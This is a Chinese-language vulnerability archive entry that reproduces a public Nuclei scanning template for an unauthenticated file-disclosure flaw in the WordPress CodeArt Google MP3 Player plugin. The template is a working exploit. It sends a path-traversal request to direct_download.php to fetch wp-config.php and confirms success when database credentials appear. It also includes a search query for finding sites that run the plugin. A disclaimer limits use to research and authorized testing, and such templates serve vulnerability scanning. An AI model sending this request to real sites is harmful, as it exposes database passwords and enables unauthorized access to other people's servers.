---
title: 'wp-googlemp3-lfi: WordPress Plugin CodeArt Google MP3 Player - File Disclosure Download'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Plugin CodeArt Google MP3 Player
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-googlemp3-lfi.yaml
biupoc_url: https://poc.biu.life/ti/6qkHh9X_YPH5xTQo8fIvbicqApZ-kYpjF6X66_9fMhU6xcgmHDto9kVJQSYV6qyq36Iie8-NMmj6yHA40u9r08BJeAOpi4wB5s4S8dG0lDhRWWa69rzCAsY2C6hHQBReVY2UqQH3hco
references:
- https://www.exploit-db.com/exploits/35460
- https://wpscan.com/vulnerability/1a52ea8b-5b6b-4c01-b9e3-675e8bfdb5c6/
- https://s4e.io/tools/wordpress-plugin-codeart-google-mp3-player-arbitrary-file-download
- https://github.com/ArtemSkit/CSCI4349_Week7
- https://ganmax.com/wordpress-codeart-google-mp3-player-file-disclosure/
- https://support.alertlogic.com/hc/en-us/articles/115005192266-WordPress-CMS-Google-MP3-Audio-Player-direct-download-php-Arbitrary-File-Download
---

# wp-googlemp3-lfi: WordPress Plugin CodeArt Google MP3 Player - File Disclosure Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6qkHh9X_YPH5xTQo8fIvbicqApZ-kYpjF6X66_9fMhU6xcgmHDto9kVJQSYV6qyq36Iie8-NMmj6yHA40u9r08BJeAOpi4wB5s4S8dG0lDhRWWa69rzCAsY2C6hHQBReVY2UqQH3hco) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Plugin CodeArt Google MP3 Player
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Plugin CodeArt Google MP3 Player allows an unauthenticated attacker to download file from server.

## PoC

```yaml
id: wp-googlemp3-lfi

info:
  name: WordPress Plugin CodeArt Google MP3 Player - File Disclosure Download
  author: theamanrawat
  severity: critical
  description: |
    WordPress Plugin CodeArt Google MP3 Player allows an unauthenticated attacker to download file from server.
  reference:
    - https://www.exploit-db.com/exploits/35460
    - https://wordpress.org/plugins/google-mp3-audio-player/
  metadata:
    verified: "true"
    max-request: 1
    publicwww-query: "/wp-content/plugins/google-mp3-audio-player/"
  tags: wp-plugin,wp,wordpress,lfi,google-mp3-audio-player,unauth,disclosure,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/google-mp3-audio-player/direct_download.php?file=../../wp-config.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_USER"
          - "DB_PASSWORD"
          - "DB_HOST"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a5ebc48494b13066015c3b8c43b3f1645d7319a94dfcaf0a3dc91af8fbf5a835022100cabf1e6f73a067d65799cacf21117a545d8c711edf1a809d9c776b93bcf8cbc9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-googlemp3-lfi-wordpress-plugin-codeart-google-mp3-player-file-disclosure-download.yaml`](../../pocs/2025/2025_wp-googlemp3-lfi-wordpress-plugin-codeart-google-mp3-player-file-disclosure-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-googlemp3-lfi.yaml
- https://www.exploit-db.com/exploits/35460
- https://wpscan.com/vulnerability/1a52ea8b-5b6b-4c01-b9e3-675e8bfdb5c6/
- https://s4e.io/tools/wordpress-plugin-codeart-google-mp3-player-arbitrary-file-download
- https://github.com/ArtemSkit/CSCI4349_Week7
- https://ganmax.com/wordpress-codeart-google-mp3-player-file-disclosure/
- https://support.alertlogic.com/hc/en-us/articles/115005192266-WordPress-CMS-Google-MP3-Audio-Player-direct-download-php-Arbitrary-File-Download
